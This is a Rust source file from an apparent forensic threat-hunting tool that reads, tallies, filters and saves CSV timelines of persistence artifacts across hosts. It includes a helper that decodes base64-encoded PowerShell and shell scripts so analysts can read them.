//! The timeline as the window holds it: the rows of the CSV, what they are
//! filtered by, and the figures the charts draw. No drawing here.

use std::path::Path;

use chrono::{Datelike, NaiveDateTime, Timelike};

use crate::csv_out::{self, COLUMNS};
use crate::hunt::Hunt;

/// The columns of the CSV, by name.
pub mod col {
    pub const TIME: usize = 0;
    pub const HOST: usize = 1;
    pub const ARTIFACT: usize = 2;
    pub const STATE: usize = 4;
    pub const TARGET_USER: usize = 5;
    pub const PROCESS: usize = 7;
    pub const USER: usize = 9;
    pub const COMMAND: usize = 12;
    pub const SOURCE: usize = 13;
    pub const HUNT: usize = 14;
    pub const SCORE: usize = 15;
    pub const WHY: usize = 16;
    pub const VERDICT: usize = 17;
    pub const NOTES: usize = 18;
}

/// The columns that say what a row is; after them come what the hunt said of
/// it and what the analyst marked.
pub const BASE_COLUMNS: usize = 14;

/// The words an analyst marks a row with, the ones the other tools use.
pub const VERDICTS: [&str; 3] = ["suspicious", "confirmed", "benign"];

/// The hunt states in the order the charts stack them, quietest first.
pub const STATES: [Hunt; 5] = [Hunt::Habitual, Hunt::Baseline, Hunt::NotEvaluated, Hunt::Candidate, Hunt::Significant];

/// Where a state is in [`STATES`]; rows of a timeline written with `--no-hunt` count as not evaluated.
pub fn state_slot(h: Hunt) -> usize {
    match h {
        Hunt::Habitual => 0,
        Hunt::Baseline => 1,
        Hunt::NotEvaluated | Hunt::None => 2,
        Hunt::Candidate => 3,
        Hunt::Significant => 4,
    }
}

/// One row of the timeline.
#[derive(Debug, Clone)]
pub struct Row {
    pub cols: [String; COLUMNS],
    /// Seconds since 1970, when the row has a date.
    pub time: Option<i64>,
    pub hunt: Hunt,
    pub score: u8,
    /// `windows` or `linux`, from the artifact.
    pub os: &'static str,
    /// The technique in words: `registry run key`.
    pub technique: String,
    /// Its host and its technique, as their place in [`Timeline::hosts`] and
    /// [`Timeline::techniques`]: the charts count by number, not by name.
    host_id: u32,
    technique_id: u32,
    /// Day of the week (Monday 0) times 24 plus the hour, UTC; 255 without a date.
    week_hour: u8,
    /// The file the row was read from, when several timelines are open
    /// without a case ([`Timeline::load_many`]): its place among them.
    pub file: u16,
    /// On how many hosts of the timeline the same entry is: the same technique
    /// running the same thing, by the identity the hunt compares hosts with.
    /// Worked out when the timeline is read; no column of the file holds it.
    pub on_hosts: u16,
}

/// What makes two rows the same entry on two hosts: the identity the hunt
/// counts hosts by (`fleet: on 3 of 40 hosts`).
fn entry_key(r: &Row) -> String {
    let e = crate::event::Event {
        computer: r.cols[col::HOST].clone(),
        artifact: r.cols[col::ARTIFACT].clone(),
        target_username: r.cols[col::TARGET_USER].clone(),
        subject_username: r.cols[col::USER].clone(),
        processname: r.cols[col::PROCESS].clone(),
        commandline: Some(r.cols[col::COMMAND].clone()),
        source_file: r.cols[col::SOURCE].clone(),
        ..Default::default()
    };
    crate::hunt::normalize::normalize(0, &e).canon
}

/// The columns a search looks in.
const SEARCHED: [usize; 10] = [col::HOST, col::ARTIFACT, col::TARGET_USER, col::PROCESS, col::USER, col::COMMAND, col::SOURCE, col::WHY, col::VERDICT, col::NOTES];

/// Whether `hay` holds `word` whatever the case of `hay`; `word` is lower
/// case already. Nothing is kept per row for it: the text of the row is read
/// as it stands.
fn holds(hay: &str, word: &str) -> bool {
    let (h, w) = (hay.as_bytes(), word.as_bytes());
    if w.is_empty() {
        return true;
    }
    if !word.is_ascii() {
        return hay.to_lowercase().contains(word);
    }
    if w.len() > h.len() {
        return false;
    }
    // the letter of the word a row is least likely to have is looked for, in
    // either case, and the whole word compared where it is found
    let at = (0..w.len()).min_by_key(|&i| commonness(w[i])).unwrap_or(0);
    let last = h.len() - w.len();
    let span = &h[at..=last + at];
    let fits = |i: usize| h[i..i + w.len()].eq_ignore_ascii_case(w);
    if w[at].is_ascii_lowercase() {
        memchr::memchr2_iter(w[at], w[at].to_ascii_uppercase(), span).any(fits)
    } else {
        memchr::memchr_iter(w[at], span).any(fits)
    }
}

/// How often a byte is met in the rows of a timeline, roughly: paths and
/// command lines are full of vowels, separators and `s`, `t`, `r`.
fn commonness(b: u8) -> u8 {
    match b {
        b'q' | b'z' | b'j' | b'x' | b'k' => 1,
        b'0'..=b'9' => 2,
        b'v' | b'w' | b'y' | b'b' | b'g' | b'h' | b'f' | b'u' | b'p' | b'l' | b'c' | b'd' | b'm' => 3,
        b'a'..=b'z' => 5,
        b' ' | b'\\' | b'/' | b'.' | b':' | b'-' | b'_' => 4,
        _ => 0,
    }
}

impl Row {
    /// The host of the row, as its place in [`Timeline::hosts`].
    pub fn host_id(&self) -> u32 {
        self.host_id
    }

    /// A row of a test: when, where, what, and what the hunt said of it.
    #[cfg(test)]
    pub(crate) fn from_fields(time: &str, host: &str, artifact: &str, command: &str, hunt: &str, score: &str) -> Row {
        let mut cols: [String; COLUMNS] = Default::default();
        cols[col::TIME] = time.into();
        cols[col::HOST] = host.into();
        cols[col::ARTIFACT] = artifact.into();
        cols[col::STATE] = "live".into();
        cols[col::COMMAND] = command.into();
        cols[col::HUNT] = hunt.into();
        cols[col::SCORE] = score.into();
        Row::new(cols)
    }

    fn new(cols: [String; COLUMNS]) -> Row {
        let time = parse_time(&cols[col::TIME]);
        let hunt = Hunt::parse(&cols[col::HUNT]).unwrap_or(Hunt::None);
        let score = cols[col::SCORE].trim().parse::<u32>().unwrap_or(0).min(100) as u8;
        let (os, technique) = technique_of(&cols[col::ARTIFACT]);
        let week_hour = time
            .and_then(|s| chrono::DateTime::from_timestamp(s, 0))
            .map(|d| (d.weekday().num_days_from_monday() * 24 + d.hour()) as u8)
            .unwrap_or(255);
        Row { cols, time, hunt, score, os, technique, host_id: 0, technique_id: 0, week_hour, file: 0, on_hosts: 0 }
    }

    /// When the row was written, as the window writes it: its first `chars`
    /// characters, and [`NO_DATE`] for a row that has none (the CSV carries
    /// the epoch there, which is no date of anything).
    pub fn when(&self, chars: usize) -> &str {
        let t = &self.cols[col::TIME];
        if self.time.is_none() && (t.trim().is_empty() || parse_instant(t).is_some()) {
            return NO_DATE;
        }
        t.get(..chars).unwrap_or(t)
    }

    pub fn is_marked(&self) -> bool {
        !self.cols[col::VERDICT].is_empty() || !self.cols[col::NOTES].is_empty()
    }

    /// The user the row is about: the one it runs as, or the one who owns it.
    pub fn user(&self) -> &str {
        if self.cols[col::USER].is_empty() {
            &self.cols[col::TARGET_USER]
        } else {
            &self.cols[col::USER]
        }
    }
}

/// What a command that carries its script encoded runs, for whoever reads the
/// row: the script of `powershell -EncodedCommand <base64>` (any short form
/// PowerShell takes: `-e`, `-ec`, `-enc`…), the text handed to
/// `FromBase64String('…')`, and the text a shell pipes into `base64 -d`. Only
/// what decodes to text is given; several pieces are given one under the other.
/// None when the command carries nothing encoded, or what it carries is not text.
pub fn decoded(command: &str) -> Option<String> {
    // (a command line is short; one that is not is no place to look for a script by hand)
    if command.len() > 256 * 1024 {
        return None;
    }
    let lower = command.to_ascii_lowercase();
    let pipes_base64 = ["base64 -d", "base64 --decode", "base64 -di", "base64 -D", "openssl base64 -d", "openssl enc -d"].iter().any(|p| command.contains(p) || lower.contains(&p.to_ascii_lowercase()));
    let from_base64 = lower.contains("frombase64string");
    let tokens: Vec<&str> = command.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | '`' | ';' | '|' | '<' | '>' | '{' | '}' | ',')).filter(|t| !t.is_empty()).collect();
    let mut out: Vec<String> = Vec::new();
    for (i, token) in tokens.iter().enumerate() {
        let after_switch = i > 0 && {
            let before = tokens[i - 1];
            let name = before.trim_start_matches(['-', '/', '\u{2013}', '\u{2014}']).to_ascii_lowercase();
            // -e, -ec, -enc ... -encodedcommand: PowerShell takes any prefix (-ep and -ex are other switches)
            name.len() < before.len() && !name.is_empty() && ("encodedcommand".starts_with(&name) || name == "ec")
        };
        if !(after_switch || pipes_base64 || from_base64) || token.len() < 16 {
            continue;
        }
        let Some(bytes) = base64(token) else { continue };
        if bytes.len() < 4 {
            continue;
        }
        // PowerShell's is UTF-16: every other byte of plain text is zero
        let text = if bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count() * 2 >= bytes.len() / 2 {
            String::from_utf16_lossy(&bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<u16>>())
        } else {
            match String::from_utf8(bytes) {
                Ok(t) => t,
                Err(_) => continue,
            }
        };
        let text = text.trim_matches(|c: char| c.is_whitespace() || c == '\u{feff}').to_string();
        let total = text.chars().count();
        let plain = text.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace() || c.is_alphabetic()).count();
        // (a path or a word of the command that happens to be base64 decodes to noise: left out)
        if total < 3 || plain * 100 < total * 90 || text.chars().any(|c| c == '\u{fffd}') {
            continue;
        }
        if !out.contains(&text) {
            out.push(text);
        }
    }
    (!out.is_empty()).then(|| out.join("\n"))
}

/// Standard Base64 (and the one of URLs), padding optional. None for a
/// character outside the alphabet, or a length no encoder gives.
fn base64(s: &str) -> Option<Vec<u8>> {
    let body = s.trim_end_matches('=');
    if body.len() % 4 == 1 || s.len() - body.len() > 2 {
        return None;
    }
    let mut out = Vec::with_capacity(body.len() / 4 * 3 + 2);
    let (mut acc, mut bits) = (0u32, 0u32);
    for c in body.bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        acc = (acc << 6) | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    Some(out)
}

/// What is said of a timeline some of whose lines did not have the 19 columns
/// (`ERR_CASE_TIMELINE_ROWS`); nothing when every line had them.
pub fn odd_rows_said(odd: usize) -> Option<String> {
    (odd > 0).then(|| {
        format!(
            "{odd} line{} of the timeline {} not have its 19 columns (cut short, a quote left open, or edited by hand). {} read all the same, with what is missing left empty; look at the file before trusting {}. A mark written from here writes every line with its 19 columns again",
            if odd == 1 { "" } else { "s" },
            if odd == 1 { "does" } else { "do" },
            if odd == 1 { "It is" } else { "They are" },
            if odd == 1 { "that row" } else { "those rows" }
        )
    })
}

/// What the window writes where a row has no date.
pub const NO_DATE: &str = "no date";

/// `2026-10-28 14:40:23.000` (or without the fraction, or with a `T`) as seconds since 1970.
pub fn parse_time(s: &str) -> Option<i64> {
    // the epoch itself is what an artifact without a date is written with
    parse_instant(s).filter(|secs| *secs > 0)
}

/// The same, the epoch and what is before it included: what was written, read.
pub fn parse_instant(s: &str) -> Option<i64> {
    let t = s.trim().trim_end_matches('Z');
    if t.is_empty() {
        return None;
    }
    for f in ["%Y-%m-%d %H:%M:%S%.f", "%Y-%m-%dT%H:%M:%S%.f"] {
        if let Ok(d) = NaiveDateTime::parse_from_str(t, f) {
            return Some(d.and_utc().timestamp());
        }
    }
    None
}

/// Seconds since 1970 as the window writes a date.
pub fn format_time(secs: i64, with_time: bool) -> String {
    match chrono::DateTime::from_timestamp(secs, 0) {
        Some(d) if with_time => d.format("%Y-%m-%d %H:%M").to_string(),
        Some(d) => d.format("%Y-%m-%d").to_string(),
        None => String::new(),
    }
}

/// `windows:persistence:deleted:windows_service` → (`windows`, `windows service`):
/// the system and the last part in words. The state (deleted, carved…) has its
/// own column.
pub fn technique_of(artifact: &str) -> (&'static str, String) {
    let mut parts = artifact.split(':');
    let os = match parts.next().unwrap_or("") {
        "windows" => "windows",
        "linux" => "linux",
        _ => "other",
    };
    let last = artifact.rsplit(':').next().unwrap_or(artifact);
    let family: Vec<&str> = artifact.split(':').collect();
    // linux:cron:user_spool reads better with its family: "cron · user spool"
    let name = if os == "linux" && family.len() == 3 { format!("{} · {}", family[1], last.replace('_', " ")) } else { last.replace('_', " ") };
    (os, name)
}

/// The timeline of a case.
#[derive(Debug, Default, Clone)]
pub struct Timeline {
    pub rows: Vec<Row>,
    /// Hosts and techniques, most rows first.
    pub hosts: Vec<(String, usize)>,
    pub techniques: Vec<(String, usize)>,
    /// First and last date of a row.
    pub span: Option<(i64, i64)>,
    /// Rows by state ([`state_slot`]) and rows the analyst marked: asked for at
    /// every frame, counted once.
    pub states: [usize; 5],
    pub marked: usize,
    /// The users the rows are about, how each entry was found (the `state`
    /// column: `live`, `deleted`…) and the systems, most rows first: what the
    /// menus of the filter offer.
    pub users: Vec<(String, usize)>,
    pub found: Vec<(String, usize)>,
    pub systems: Vec<(String, usize)>,
    /// Lines of the file that did not have the 19 columns (cut short, a quote
    /// left open, edited by hand): read all the same, counted here to be said.
    pub odd_rows: usize,
}

/// How a reading that was stopped ends ([`Reading::cancel`]).
pub const CANCELLED: &str = "the reading was stopped";

/// How much of a timeline is read at a time.
const BLOCK: usize = 64 * 1024 * 1024;

/// A reading of timelines as whoever waits for it sees it: how far it is,
/// and the switch that stops it.
#[derive(Debug, Default)]
pub struct Reading {
    /// Bytes read so far, of how many.
    pub done: std::sync::atomic::AtomicU64,
    pub total: std::sync::atomic::AtomicU64,
    /// Set to stop the reading at the next block.
    pub cancel: std::sync::atomic::AtomicBool,
    /// Bytes read at a time; 0 is [`BLOCK`]. (A test reads a few bytes at a
    /// time, so that every line is at the edge of a block once.)
    pub block: usize,
}

/// Where the reader of a CSV is, as far as the ends of lines go: a line
/// break inside a quoted field is part of the field, not the end of a row.
/// The same rules as the `csv` crate reads by: a quote opens a quoted field
/// only at the start of a field; inside one, two quotes are one quote and a
/// single quote closes it; a quote in the middle of a field that was not
/// opened by one is a character like any other.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Cut {
    FieldStart,
    Unquoted,
    Quoted,
    /// A quote was read inside a quoted field: the next byte says whether it
    /// closed the field or was the first of two.
    QuoteInQuoted,
}

/// The places in `buf`, from `from` on, right after the line break that
/// ends a row. `state` is where the reader was at `from`, and is left where
/// it is at the end of `buf`.
fn cut_at_lines(buf: &[u8], from: usize, state: &mut Cut) -> Vec<usize> {
    let mut cuts = Vec::new();
    let mut i = from;
    while i < buf.len() {
        match *state {
            // inside quotes nothing matters until the next quote
            Cut::Quoted => match memchr::memchr(b'"', &buf[i..]) {
                Some(at) => {
                    i += at + 1;
                    *state = Cut::QuoteInQuoted;
                }
                None => i = buf.len(),
            },
            // outside quotes, until the next comma or line break
            Cut::Unquoted => match memchr::memchr3(b',', b'\n', b'\r', &buf[i..]) {
                Some(at) => {
                    i += at;
                    *state = Cut::FieldStart;
                    if buf[i] == b'\n' {
                        cuts.push(i + 1);
                    }
                    i += 1;
                }
                None => i = buf.len(),
            },
            Cut::FieldStart | Cut::QuoteInQuoted => {
                let b = buf[i];
                *state = match (b, *state) {
                    (b'"', Cut::FieldStart) | (b'"', Cut::QuoteInQuoted) => Cut::Quoted,
                    (b',', _) | (b'\r', _) => Cut::FieldStart,
                    (b'\n', _) => {
                        cuts.push(i + 1);
                        Cut::FieldStart
                    }
                    _ => Cut::Unquoted,
                };
                i += 1;
            }
        }
    }
    cuts
}

fn counted<'a>(values: impl Iterator<Item = &'a str>) -> Vec<(String, usize)> {
    let mut m: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
    for v in values {
        *m.entry(v).or_default() += 1;
    }
    let mut out: Vec<(String, usize)> = m.into_iter().map(|(k, n)| (k.to_string(), n)).collect();
    out.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
    out
}

impl Timeline {
    /// The timeline of these rows: who its hosts, techniques and users are
    /// and how many rows each has, its span, and for each row on how many
    /// hosts its entry is. One pass over the rows for all the counts, by as
    /// many threads as the machine gives; on a timeline of two million rows
    /// it takes a fifth of what counting each thing in turn took.
    pub fn from_rows(mut rows: Vec<Row>) -> Timeline {
        use rayon::prelude::*;
        use std::collections::HashMap;
        #[derive(Default)]
        struct Tally<'a> {
            hosts: HashMap<&'a str, usize>,
            techniques: HashMap<&'a str, usize>,
            users: HashMap<&'a str, usize>,
            found: HashMap<&'a str, usize>,
            systems: HashMap<&'a str, usize>,
            states: [usize; 5],
            marked: usize,
            span: Option<(i64, i64)>,
        }
        fn add<'a>(into: &mut HashMap<&'a str, usize>, from: HashMap<&'a str, usize>) {
            for (k, n) in from {
                *into.entry(k).or_default() += n;
            }
        }
        fn listed(m: HashMap<&str, usize>) -> Vec<(String, usize)> {
            let mut out: Vec<(String, usize)> = m.into_iter().map(|(k, n)| (k.to_string(), n)).collect();
            out.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
            out
        }
        let tally = rows
            .par_iter()
            .fold(Tally::default, |mut t, r| {
                *t.hosts.entry(r.cols[col::HOST].as_str()).or_default() += 1;
                *t.techniques.entry(r.technique.as_str()).or_default() += 1;
                *t.users.entry(r.user()).or_default() += 1;
                *t.found.entry(r.cols[col::STATE].as_str()).or_default() += 1;
                *t.systems.entry(r.os).or_default() += 1;
                t.states[state_slot(r.hunt)] += 1;
                t.marked += r.is_marked() as usize;
                if let Some(time) = r.time {
                    t.span = Some(t.span.map_or((time, time), |(lo, hi)| (lo.min(time), hi.max(time))));
                }
                t
            })
            .reduce(Tally::default, |mut a, b| {
                add(&mut a.hosts, b.hosts);
                add(&mut a.techniques, b.techniques);
                add(&mut a.users, b.users);
                add(&mut a.found, b.found);
                add(&mut a.systems, b.systems);
                for (x, y) in a.states.iter_mut().zip(b.states) {
                    *x += y;
                }
                a.marked += b.marked;
                a.span = match (a.span, b.span) {
                    (Some((a0, a1)), Some((b0, b1))) => Some((a0.min(b0), a1.max(b1))),
                    (one, other) => one.or(other),
                };
                a
            });
        let Tally { hosts, techniques, users, found, systems, states, marked, span } = tally;
        let (hosts, techniques, users, found, systems) = (listed(hosts), listed(techniques), listed(users), listed(found), listed(systems));
        {
            let host_ids: HashMap<&str, u32> = hosts.iter().enumerate().map(|(i, h)| (h.0.as_str(), i as u32)).collect();
            let technique_ids: HashMap<&str, u32> = techniques.iter().enumerate().map(|(i, t)| (t.0.as_str(), i as u32)).collect();
            rows.par_iter_mut().for_each(|r| {
                r.host_id = host_ids.get(r.cols[col::HOST].as_str()).copied().unwrap_or(0);
                r.technique_id = technique_ids.get(r.technique.as_str()).copied().unwrap_or(0);
            });
        }
        // On how many hosts each entry is. The key of an entry is a long text: what is
        // kept of each is 128 bits of it (two hashes with different keys), 16 bytes a
        // row where the texts were several hundred. The rows are put in the order of
        // their key, and the hosts of each run of the same key are counted.
        {
            use std::hash::{BuildHasher, Hasher};
            let (one, two) = (std::collections::hash_map::RandomState::new(), std::collections::hash_map::RandomState::new());
            let mut keys: Vec<((u64, u64), u32, u32)> = rows
                .par_iter()
                .enumerate()
                .map(|(i, r)| {
                    let key = entry_key(r);
                    let (mut a, mut b) = (one.build_hasher(), two.build_hasher());
                    a.write(key.as_bytes());
                    b.write(key.as_bytes());
                    ((a.finish(), b.finish()), r.host_id, i as u32)
                })
                .collect();
            keys.par_sort_unstable();
            // (each run of the same key: its hosts are in order, so the different ones are counted in passing)
            let mut on = vec![1u16; rows.len()];
            let mut start = 0;
            while start < keys.len() {
                let mut end = start + 1;
                let mut hosts_of = 1usize;
                while end < keys.len() && keys[end].0 == keys[start].0 {
                    hosts_of += (keys[end].1 != keys[end - 1].1) as usize;
                    end += 1;
                }
                let n = hosts_of.min(u16::MAX as usize) as u16;
                for k in &keys[start..end] {
                    on[k.2 as usize] = n;
                }
                start = end;
            }
            rows.par_iter_mut().zip(on).for_each(|(r, n)| r.on_hosts = n);
        }
        Timeline { rows, hosts, techniques, span, states, marked, users, found, systems, odd_rows: 0 }
    }

    /// Reads a faramir CSV. A file that is not one (another header) is refused.
    pub fn load(path: &Path) -> Result<Timeline, String> {
        Timeline::load_many_with(&[path.to_path_buf()], &Reading::default())
    }

    /// Whether the file is there and starts as a timeline faramir wrote: its
    /// first line and nothing else is read. What `load` would refuse, said
    /// before anything is opened on it.
    pub fn check_header(path: &Path) -> Result<(), String> {
        let mut reader = csv::ReaderBuilder::new().has_headers(true).flexible(true).from_path(path).map_err(|e| format!("{}: {e}", path.display()))?;
        Timeline::header_of(&mut reader, path).map(|_| ())
    }

    /// The first line of the file, checked: faramir's 19 columns, as written now
    /// or before. A byte order mark before them (a file saved by a spreadsheet)
    /// is not part of the first name.
    fn header_of(reader: &mut csv::Reader<std::fs::File>, path: &Path) -> Result<(), String> {
        let header = reader.byte_headers().map_err(|e| format!("{}: {e}", path.display()))?.iter().map(|f| String::from_utf8_lossy(f).into_owned()).collect::<Vec<_>>().join(",");
        Timeline::header_said(&header, path)
    }

    /// Whether the first line of a file is the header of a timeline.
    fn header_said(header: &str, path: &Path) -> Result<(), String> {
        let header = header.trim_start_matches('\u{feff}');
        if header.trim().is_empty() {
            return Err(format!("{}: the file is empty: not a faramir timeline (its first line is faramir's 19 columns)", path.display()));
        }
        if !csv_out::is_header(header.trim_end()) {
            return Err(format!("{}: not a faramir timeline (its first line is not faramir's 19 columns)", path.display()));
        }
        Ok(())
    }

    /// Reads several faramir CSVs as one timeline (the timelines of a case of
    /// agentc00pr, one a host): the rows in the order of time, the ones
    /// without a date first, each knowing the file it came from.
    pub fn load_many(paths: &[std::path::PathBuf]) -> Result<Timeline, String> {
        Timeline::load_many_with(paths, &Reading::default())
    }

    /// [`Timeline::load_many`], told how far it is (`reading.done` of
    /// `reading.total` bytes) and stopped when `reading.cancel` is set
    /// (`Err` with [`CANCELLED`]). This is what a thread behind the window
    /// runs: nothing of it is done by the thread that draws.
    pub fn load_many_with(paths: &[std::path::PathBuf], reading: &Reading) -> Result<Timeline, String> {
        use std::sync::atomic::Ordering;
        let total: u64 = paths.iter().map(|p| std::fs::metadata(p).map(|m| m.len()).unwrap_or(0)).sum();
        reading.total.store(total, Ordering::Relaxed);
        reading.done.store(0, Ordering::Relaxed);
        let mut rows = Vec::new();
        let mut odd_rows = 0;
        for (i, p) in paths.iter().enumerate() {
            let before = rows.len();
            odd_rows += Timeline::read_rows(p, &mut rows, reading)?;
            if i > 0 {
                for r in rows[before..].iter_mut() {
                    r.file = i as u16;
                }
            }
        }
        // (the estimate of how many rows there would be was above the count: the rest is given back)
        rows.shrink_to_fit();
        if paths.len() > 1 {
            rows.sort_by_key(|r| r.time.unwrap_or(0));
        }
        if reading.cancel.load(Ordering::Relaxed) {
            return Err(CANCELLED.to_string());
        }
        Ok(Timeline { odd_rows, ..Timeline::from_rows(rows) })
    }

    /// The rows of the file added to `rows`, and how many of its lines did
    /// not have the 19 columns. Nothing in a line stops the reading: bytes
    /// that are not UTF-8 (a file saved in another encoding) are read as the
    /// replacement character, a line cut short has its missing columns empty,
    /// and what a line has past the 19th is not read.
    ///
    /// The file is read a block at a time (64 MB), each block cut into
    /// pieces at the end of a line ([`cut_at_lines`]) and the pieces read by
    /// as many threads as the machine gives: a 580 MB timeline of two
    /// million rows is read in a fraction of the time one thread takes. The
    /// room for the rows is asked for once, from how many the first block
    /// held, so that the list does not grow by copying itself.
    fn read_rows(path: &Path, rows: &mut Vec<Row>, reading: &Reading) -> Result<usize, String> {
        use rayon::prelude::*;
        use std::io::Read;
        use std::sync::atomic::Ordering;
        let said = |e: &dyn std::fmt::Display| format!("{}: {e}", path.display());
        let mut file = std::fs::File::open(path).map_err(|e| said(&e))?;
        let size = file.metadata().map(|m| m.len()).unwrap_or(0);
        let block = if reading.block == 0 { BLOCK } else { reading.block };
        let pieces = rayon::current_num_threads().max(1) * 2;
        let (mut buf, mut state, mut scanned, mut header, mut odd) = (Vec::<u8>::new(), Cut::FieldStart, 0usize, false, 0usize);
        let mut ends = false;
        while !ends {
            if reading.cancel.load(Ordering::Relaxed) {
                return Err(CANCELLED.to_string());
            }
            let got = file.by_ref().take(block as u64).read_to_end(&mut buf).map_err(|e| said(&e))?;
            ends = got < block;
            // where lines end in what was just read (the state of the reading carries over)
            let mut cuts = cut_at_lines(&buf, scanned, &mut state);
            scanned = buf.len();
            if ends && cuts.last().copied() != Some(buf.len()) {
                cuts.push(buf.len());
            }
            let Some(&last) = cuts.last() else {
                reading.done.fetch_add(got as u64, Ordering::Relaxed);
                continue;
            };
            let mut from = 0;
            if !header {
                // the first line: faramir's 19 columns, or the file is not a timeline
                let first = cuts[0];
                let line = String::from_utf8_lossy(&buf[..first]);
                let mut reader = csv::ReaderBuilder::new().has_headers(false).flexible(true).from_reader(line.as_bytes());
                let mut rec = csv::ByteRecord::new();
                let line = match reader.read_byte_record(&mut rec) {
                    Ok(true) => rec.iter().map(|f| String::from_utf8_lossy(f).into_owned()).collect::<Vec<_>>().join(","),
                    Ok(false) => String::new(),
                    Err(e) => return Err(said(&e)),
                };
                Timeline::header_said(&line, path)?;
                header = true;
                from = first;
            }
            // the block in pieces of about the same size, each ending where a line ends
            let want = ((last - from) / pieces).max(1);
            let mut bounds = vec![from];
            for &c in &cuts {
                if c > from && (c - bounds[bounds.len() - 1] >= want || c == last) {
                    bounds.push(c);
                }
            }
            let cancel = &reading.cancel;
            let parsed: Vec<Result<(Vec<Row>, usize), String>> = bounds
                .par_windows(2)
                .map(|w| {
                    let piece = &buf[w[0]..w[1]];
                    let mut reader = csv::ReaderBuilder::new().has_headers(false).flexible(true).from_reader(piece);
                    let (mut rows, mut odd) = (Vec::with_capacity(piece.len() / 200), 0);
                    let mut rec = csv::ByteRecord::new();
                    loop {
                        match reader.read_byte_record(&mut rec) {
                            Ok(true) => {}
                            Ok(false) => break,
                            Err(e) => return Err(e.to_string()),
                        }
                        if rec.len() != COLUMNS {
                            odd += 1;
                        }
                        let mut cols: [String; COLUMNS] = Default::default();
                        for (i, f) in rec.iter().take(COLUMNS).enumerate() {
                            let f = String::from_utf8_lossy(f);
                            // (save() escapes again: reading the escaped value would add a `'` on every save)
                            cols[i] = csv_out::undefuse(&f).to_string();
                        }
                        rows.push(Row::new(cols));
                        if rows.len() % 4096 == 0 && cancel.load(Ordering::Relaxed) {
                            break;
                        }
                    }
                    Ok((rows, odd))
                })
                .collect();
            let first_block = rows.is_empty();
            for piece in parsed {
                let (mut of_piece, odd_of_piece) = piece.map_err(|e| said(&e))?;
                rows.append(&mut of_piece);
                odd += odd_of_piece;
            }
            if first_block && !ends && last > 0 {
                // as many rows a byte as so far, and a little more, for the whole of the file
                let expected = (rows.len() as f64 * (size as f64 / last as f64) * 1.03) as usize;
                rows.reserve_exact(expected.saturating_sub(rows.len()));
            }
            // what is after the last whole line waits for the next block
            buf.drain(..last);
            scanned -= last;
            reading.done.fetch_add(got as u64, Ordering::Relaxed);
        }
        if !header {
            Timeline::header_said("", path)?;
        }
        Ok(odd)
    }

    /// Writes the timeline back, as faramir writes it (the analyst's marks changed).
    pub fn save(&self, path: &Path) -> std::io::Result<()> {
        self.save_file(path, None)
    }

    /// Writes back the rows read from one of the files of [`Timeline::load_many`]
    /// (`only`: its place among them), or every row.
    pub fn save_file(&self, path: &Path, only: Option<u16>) -> std::io::Result<()> {
        use std::io::Write;
        // (beside the timeline, under a name no other writing has)
        let tmp = crate::statefile::tmp_beside(path);
        let write = || -> std::io::Result<()> {
            let mut w = std::io::BufWriter::new(std::fs::File::create(&tmp)?);
            writeln!(w, "{}", csv_out::HEADER)?;
            // (the lines are put into text by as many threads as the machine gives, 8,192
            // rows at a time, and written in their order)
            use rayon::prelude::*;
            for part in self.rows.chunks(8192 * rayon::current_num_threads().max(1)) {
                let texts: Vec<String> = part
                    .par_chunks(8192)
                    .map(|rows| {
                        let mut text = String::with_capacity(rows.len() * 320);
                        for r in rows.iter().filter(|r| only.is_none_or(|f| r.file == f)) {
                            let c = &r.cols;
                            for (i, f) in c[..14].iter().enumerate() {
                                if i > 0 {
                                    text.push(',');
                                }
                                text.push_str(&csv_out::q(f));
                            }
                            text.push_str(&csv_out::tail(&c[col::HUNT], &c[col::SCORE], &c[col::WHY], &c[col::VERDICT], &c[col::NOTES]));
                            text.push('\n');
                        }
                        text
                    })
                    .collect();
                for text in texts {
                    w.write_all(text.as_bytes())?;
                }
            }
            w.flush()?;
            // (dropped here: on Windows a file that is open is not renamed)
            drop(w);
            std::fs::rename(&tmp, path)
        };
        // a write that fails (the disk is full, the timeline is open in another program)
        // leaves the timeline as it was, and no half-written file beside it
        write().inspect_err(|_| {
            let _ = std::fs::remove_file(&tmp);
        })
    }

    /// Sets the verdict and notes of a row.
    pub fn mark(&mut self, row: usize, verdict: &str, notes: &str) {
        if let Some(r) = self.rows.get_mut(row) {
            let mut cols = r.cols.clone();
            cols[col::VERDICT] = verdict.to_string();
            cols[col::NOTES] = notes.to_string();
            // (what was worked out when the timeline was read stays: a mark changes none of it)
            let (host_id, technique_id, file, on_hosts) = (r.host_id, r.technique_id, r.file, r.on_hosts);
            let was = r.is_marked();
            *r = Row::new(cols);
            (r.host_id, r.technique_id, r.file, r.on_hosts) = (host_id, technique_id, file, on_hosts);
            // (the count moves by this row: counting every row at each mark made marking many rows slow)
            match (was, r.is_marked()) {
                (false, true) => self.marked += 1,
                (true, false) => self.marked = self.marked.saturating_sub(1),
                _ => {}
            }
        }
    }

    pub fn count(&self, h: Hunt) -> usize {
        self.states[state_slot(h)]
    }

    /// A row as a line of the CSV, as faramir writes it.
    pub fn line(&self, row: usize) -> String {
        match self.rows.get(row) {
            Some(r) => {
                let base: Vec<String> = r.cols[..14].iter().map(|f| csv_out::q(f)).collect();
                let c = &r.cols;
                format!("{}{}", base.join(","), csv_out::tail(&c[col::HUNT], &c[col::SCORE], &c[col::WHY], &c[col::VERDICT], &c[col::NOTES]))
            }
            None => String::new(),
        }
    }
}

/// What the rows shown are narrowed by. Every chart sets a part of it.
#[derive(Debug, Clone, Default, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Filter {
    /// Words that must all be in the row (any column), any case.
    pub text: String,
    /// The states shown, by [`state_slot`]; none set means all.
